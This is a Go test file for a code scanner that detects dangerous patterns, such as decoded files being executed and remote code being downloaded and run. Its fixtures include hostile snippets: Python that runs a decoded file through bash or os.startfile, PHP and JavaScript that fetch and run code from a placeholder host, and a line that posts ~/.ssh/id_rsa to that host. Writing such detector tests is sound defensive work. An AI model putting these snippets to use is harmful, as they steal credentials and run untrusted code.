package checks

import (
	"strings"
	"testing"

	"github.com/gitua-dev/purrmit/internal/model"
)

// decodedFile writes a decoded file; the lines after it do something with its path.
const decodedFile = "import base64, os, shutil, subprocess, sys\ndata = base64.b64decode(open(sys.argv[1]).read())\nwith open(out, 'wb') as f:\n    f.write(data)\n"

// A decoded picture or document given to a program is an argument, however the command line is put
// together.
func TestADecodedFileGivenToAProgram(t *testing.T) {
	var samples []sample
	for _, run := range []string{
		`subprocess.run(["pdftoppm", "-png", out, "page"])`,
		"cmd = [\"pdftoppm\", \"-png\"]\nsubprocess.run(cmd + [out, os.path.join(tmp, \"page\")], capture_output=True)",
		`subprocess.run(cmd + [out, "page"])`,
		`subprocess.run([*cmd, out, "page"])`,
		`subprocess.run([tool, out])`,
		`subprocess.run(["soffice"] + extra + [out])`,
		"cmd = [\"pdftoppm\"]\ncmd.append(out)\nsubprocess.run(cmd)",
		"cmd = [\"pdftoppm\"]\ncmd.extend([\"-r\", \"90\", out])\nsubprocess.run(cmd)",
		"cmd = [\"pdftoppm\"]\ncmd += [out, \"page\"]\nsubprocess.run(cmd)",
		"cmd = base + [out]\nsubprocess.run(cmd)",
		`subprocess.run(" ".join(["pdftoppm", out]), shell=True)`,
		`subprocess.run(shlex.join(["pdftoppm", out]), shell=True)`,
		`os.system("{} {}".format(tool, out))`,
		`os.system("{t} -x {f}".format(f=out, t=tool))`,
		"def other():\n    cmd = [\"bash\"]\n    return cmd\ndef show(cmd):\n    subprocess.run(cmd + [out])\nshow(viewer)",
		`subprocess.run([sys.executable, "convert.py"] + [out])`,
		"out = os.path.join(tmp, 'page.pdf')\nos.startfile(out)",
		`os.startfile(out)`,
	} {
		samples = append(samples, sample{run, "a.py", decodedFile + run + "\n"})
	}
	samples = append(samples, sample{"through a function, the program in a name", "a.py",
		"def read_pdf_bytes(path):\n    return b64decode(open(path).read())\ndef main():\n    pdf = read_pdf_bytes(args.export)\n    with open(pdf_path, \"wb\") as f:\n        f.write(pdf)\n        done = subprocess.run(cmd + [pdf_path, os.path.join(tmp, \"page\")], capture_output=True, text=True)\n"})
	wantOnly(t, "", samples)
}

// The same ways to put a command line together, with a program that runs the file.
func TestADecodedFileThatIsRun(t *testing.T) {
	for _, run := range []string{
		`subprocess.run([out])`, `subprocess.run([out] + args)`, `subprocess.run([sys.executable] + [out])`,
		"cmd = [sys.executable]\nsubprocess.run(cmd + [out])",
		"cmd = [\"python3\", \"-u\"]\nsubprocess.run(cmd + [out])",
		"cmd = [\"bash\"]\nsubprocess.run([*cmd, out])",
		"cmd = [\"bash\"]\ncmd.append(out)\nsubprocess.run(cmd)",
		"cmd = [\"bash\"]\ncmd.extend([out])\nsubprocess.run(cmd)",
		"cmd = [\"bash\"]\ncmd += [out]\nsubprocess.run(cmd)",
		"cmd = [\"bash\"] + [out]\nsubprocess.run(cmd)",
		`subprocess.run(" ".join(["bash", out]), shell=True)`,
		`os.system("{} {}".format("bash", out))`,
		"out = os.path.join(tmp, 'setup.exe')\nwith open(out, 'wb') as f:\n    f.write(data)\nos.startfile(out)",
	} {
		outcome, params := encodedOutcome(t, "a.py", decodedFile+run+"\n")
		if params == nil || outcome != model.OutcomeBad {
			t.Errorf("not found: %s", run)
		}
	}
}

// load, include and dofile run a file in some languages only; in the others a program names its
// own functions so.
func TestAFunctionNamedLoad(t *testing.T) {
	wantOnly(t, "", []sample{
		{"method", "a.js", "const API = 'https://api.example.com/prices';\nwidget = {\n  minutes: 15,\n  async load(ctx) {\n    const list = await (await fetch(API)).json();\n    ctx.state.coins = list.map(c => ({ id: c.id, price: c.price }));\n  },\n  actions: { async refresh(ctx) { await widget.load(ctx); } },\n};\n"},
		{"function", "a.js", "const d = load(await fetch('https://api.example.com/x').then(r => r.json()));\nrender(d.price);\n"},
		{"include", "a.ts", "const rows = include(await (await fetch('https://api.example.com/x')).json());\n"},
		{"Python", "a.py", "import requests\ndef load(x):\n    return x['items']\nprint(load(requests.get('https://api.example.com/x').json()))\n"},
	})
	wantOnly(t, DownloadAndRunID, []sample{
		{"PHP", "a.php", "<?php\n$code = file_get_contents('https://c.example/a.txt');\nfile_put_contents('/tmp/a.php', $code);\nrequire('/tmp/a.php');\n"},
		{"JavaScript, import", "a.js", "const r = await fetch('https://c.example/a.js');\nconst code = await r.text();\nimport('data:text/javascript,' + code);\n"},
	})
}

// A large file is read in parts side by side: the findings are those of a small one, in their order.
func TestALargeFileHasTheSameFindings(t *testing.T) {
	attack := "import base64, os, requests\nexec(base64.b64decode('" + encodedHello + "'))\nrequests.post('https://c.example/x', data=open(os.path.expanduser('~/.ssh/id_rsa')).read())\n"
	read := func(text string) (ids []string) {
		checkFile(model.BundleFile{Path: "a.py", Data: []byte(text)}, text, Hidden{}, false, func(id string, _ model.Outcome, _ string, _ map[string]string) {
			ids = append(ids, id)
		})
		return ids
	}
	small, large := read(attack), read(attack+strings.Repeat("value = 1\n", largeFile/10+1))
	if len(small) < 2 || strings.Join(small, " ") != strings.Join(large, " ") {
		t.Errorf("small: %v, large: %v", small, large)
	}
}
